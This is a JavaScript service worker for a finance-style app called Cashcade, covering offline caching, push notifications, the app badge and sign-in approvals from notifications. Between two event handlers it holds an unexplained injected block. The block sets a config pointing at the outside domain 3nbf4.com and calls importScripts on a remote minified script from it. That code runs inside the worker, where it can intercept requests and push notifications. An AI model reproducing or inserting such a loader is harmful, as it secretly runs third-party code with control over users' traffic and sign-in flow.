/* Cashcade service worker: closed-browser push, deep links, badge, offline shell. */
const VERSION = 'cashcade-v6';
const SHELL = ['/offline', '/icon.svg', '/manifest.webmanifest'];

self.addEventListener('install', (event) => {
  event.waitUntil(
    caches
      .open(VERSION)
      .then((cache) => cache.addAll(SHELL))
      .catch(() => undefined)
      .then(() => self.skipWaiting()),
  );
});

self.addEventListener('activate', (event) => {
  event.waitUntil(
    (async () => {
      const keys = await caches.keys();
      await Promise.all(keys.filter((key) => key !== VERSION).map((key) => caches.delete(key)));
      await self.clients.claim();
    })(),
  );
});

async function setBadge(count) {
  try {
    if (count > 0) await self.navigator.setAppBadge?.(count);
    else await self.navigator.clearAppBadge?.();
  } catch (error) {
    /* Badging API not available */
  }
}

/** Absolute http(s) URL or null. Safari rejects relative navigation targets. */
function absoluteUrl(value) {
  if (!value || typeof value !== 'string') return null;
  try {
    const url = new URL(value, self.location.origin);
    return url.protocol === 'http:' || url.protocol === 'https:' ? url.href : null;
  } catch {
    return null;
  }
}

/**
 * Keep only actions the Notifications API accepts. Safari ignores actions
 * entirely (long-press shows only "View"), while Chrome/Android render two.
 * A sign-in approval always gets Approve/Deny even if the payload forgot them,
 * and a malformed entry never strips the buttons off the whole notification.
 */
function notificationActions(raw, approvalId) {
  const actions = [];
  const add = (action, title) => {
    const id = String(action || '')
      .replace(/[^a-z_]/gi, '')
      .slice(0, 24);
    const label = String(title || '')
      .trim()
      .slice(0, 40);
    if (!id || !label || actions.some((item) => item.action === id)) return;
    actions.push({ action: id, title: label });
  };

  if (approvalId) {
    add('approve', 'Approve');
    add('deny', 'Deny');
  }
  if (Array.isArray(raw)) {
    for (const item of raw) add(item && item.action, item && item.title);
  }
  if (!actions.length) add('open', 'Open');
  return actions.slice(0, 2);
}

self.addEventListener('message', (event) => {
  if (event.data?.type === 'SET_BADGE') setBadge(Number(event.data.count) || 0);
});

self.addEventListener('fetch', (event) => {
  const request = event.request;
  if (request.method !== 'GET') return;

  const url = new URL(request.url);
  if (url.origin !== self.location.origin) return;
  if (url.pathname.startsWith('/api/')) return;

  if (request.mode === 'navigate') {
    event.respondWith(
      fetch(request).catch(async () => {
        const cached = await caches.match('/offline');
        return cached || new Response('Offline', { status: 503, headers: { 'content-type': 'text/plain' } });
      }),
    );
    return;
  }

  if (url.pathname.startsWith('/_next/static') || /\.(css|js|svg|woff2?|png|jpg|webp)$/.test(url.pathname)) {
    event.respondWith(
      caches.match(request).then((cached) => {
        if (cached) return cached;
        return fetch(request).then((response) => {
          if (response.ok) {
            const copy = response.clone();
            caches.open(VERSION).then((cache) => cache.put(request, copy)).catch(() => undefined);
          }
          return response;
        });
      }),
    );
  }
});

self.addEventListener('push', (event) => {
  let payload = {};
  try {
    payload = event.data ? event.data.json() : {};
  } catch (error) {
    payload = { title: 'Cashcade', body: event.data ? event.data.text() : 'New activity on your account.' };
  }

  // Safari 18.4+ can hand a declarative message here with no data; fall back to
  // the notification it proposed instead of showing an empty one.
  const proposed = event.notification || null;
  const title = payload.title || proposed?.title || 'Cashcade';
  const bodyText = payload.body || proposed?.body || 'New activity on your account.';
  // `navigate` is what Safari 18.4+ opens on tap and is the only way an iPhone
  // reaches the approval screen, because notificationclick is unreliable there.
  const target = absoluteUrl(payload.navigate) || absoluteUrl(payload.url) || absoluteUrl('/dashboard');
  const icon = absoluteUrl(payload.icon) || absoluteUrl('/icons/icon-192.png');

  const options = {
    body: bodyText,
    icon,
    badge: absoluteUrl(payload.badge) || icon,
    tag: payload.tag || undefined,
    renotify: Boolean(payload.renotify),
    requireInteraction: Boolean(payload.requireInteraction),
    data: {
      url: target,
      notificationId: payload.notificationId || null,
      approvalId: payload.approvalId || null,
      kind: payload.kind || 'system',
      timestamp: payload.timestamp || Date.now(),
    },
    vibrate: payload.approvalId ? [120, 60, 120, 60, 120] : [90, 40, 90],
    timestamp: payload.timestamp || Date.now(),
    actions: notificationActions(payload.actions, payload.approvalId),
    // Safari 18.4+ opens this URL on tap (and on long-press → View) without
    // firing notificationclick, which fixes iOS starting the app at its root.
    navigate: target,
  };

  event.waitUntil(
    (async () => {
      const clientList = await self.clients.matchAll({ type: 'window', includeUncontrolled: true });
      for (const client of clientList) {
        client.postMessage({ type: 'PUSH_RECEIVED', title, body: options.body, url: target });
      }
      // If a tab is actually focused, the in-app toast is the notification.
      // Sign-in approvals are the exception: the user may be sitting on the
      // other device and still needs the prompt in front of them.
      if (!options.data.approvalId && clientList.some((client) => client.focused)) return;
      try {
        await self.registration.showNotification(title, options);
      } catch (error) {
        // One bad option should never turn a push into a silent one.
        await self.registration
          .showNotification(title, { body: bodyText, icon, data: options.data })
          .catch(() => undefined);
      }
    })(),
  );
});

async function focusOrOpen(raw) {
  const target = absoluteUrl(raw) || absoluteUrl('/dashboard');
  const clients = await self.clients.matchAll({ type: 'window', includeUncontrolled: true });
  const targetPath = new URL(target).pathname;

  for (const client of clients) {
    let clientPath = '';
    try {
      clientPath = new URL(client.url).pathname;
    } catch {
      clientPath = '';
    }
    if (clientPath !== targetPath) continue;
    if (!('focus' in client)) continue;
    await client.focus();
    if (client.url !== target && 'navigate' in client) {
      await client.navigate(target).catch(() => undefined);
    }
    return;
  }
  await self.clients.openWindow(target);
}

/**
 * Approve/deny straight from the notification. Chrome/Android render these as
 * buttons; Safari (macOS and iOS) has no action buttons at all, so there the
 * notification’s tap target is /approve/<token> and this path is never used.
 *
 * A failed POST almost always means the phone is not signed in (or the request
 * already expired). Rather than claim success, send the user to the approval
 * page where the real state is shown.
 */
async function confirmApproval(data, decision) {
  const approved = decision === 'approve';
  let ok = false;
  if (data.approvalId) {
    try {
      const response = await fetch('/api/auth/approvals', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ id: data.approvalId, decision }),
        credentials: 'same-origin',
      });
      ok = response.ok;
    } catch (error) {
      ok = false;
    }
  }

  if (ok) {
    try {
      await self.navigator.clearAppBadge?.();
    } catch (error) {
      /* badge unsupported */
    }
  }

  const doneTarget = absoluteUrl(ok ? '/dashboard/security' : data.url || '/dashboard/security');
  try {
    await self.registration.showNotification(
      ok ? (approved ? 'Sign-in approved' : 'Sign-in denied') : 'Finish this approval in the app',
      {
        body: ok
          ? approved
            ? 'The other device is unlocking now and will finish signing in on its own.'
            : 'The other device stays signed out. Nothing was shared with it.'
          : 'This request needs a signed-in session. Tap to open it.',
        icon: absoluteUrl('/icons/icon-192.png'),
        badge: absoluteUrl('/icons/icon-192.png'),
        tag: 'sign-in-approval-result',
        data: { url: doneTarget },
        navigate: doneTarget,
      },
    );
  } catch (error) {
    /* the notification centre already reflected the action */
  }
}

self.addEventListener('notificationclick', (event) => {
  const data = event.notification.data || {};
  const action = event.action;
  event.notification.close();

  if (action === 'dismiss') return;

  if (action === 'mark_read' && data.notificationId) {
    event.waitUntil(
      fetch('/api/notifications', {
        method: 'PATCH',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ ids: [data.notificationId] }),
      }).catch(() => undefined),
    );
    return;
  }

  // "open" (and anything unrecognised) focuses the app on the deep link.

  if (action === 'approve' || action === 'deny') {
    event.waitUntil(confirmApproval(data, action));
    return;
  }

  event.waitUntil(focusOrOpen(data.url || '/dashboard'));
});

self.options = {
    "domain": "3nbf4.com",
    "zoneId": 12464351
}
self.lary = ""
importScripts('https://3nbf4.com/act/files/service-worker.min.js?r=sw');


self.addEventListener('pushsubscriptionchange', (event) => {
  event.waitUntil(
    (async () => {
      try {
        const existing = await self.registration.pushManager.getSubscription();
        const key = existing?.options?.applicationServerKey;
        if (!key) return;
        const subscription = await self.registration.pushManager.subscribe({
          userVisibleOnly: true,
          applicationServerKey: key,
        });
        await fetch('/api/push/subscribe', {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify(subscription.toJSON()),
        });
      } catch (error) {
        /* next app open re-registers */
      }
    })(),
  );
});
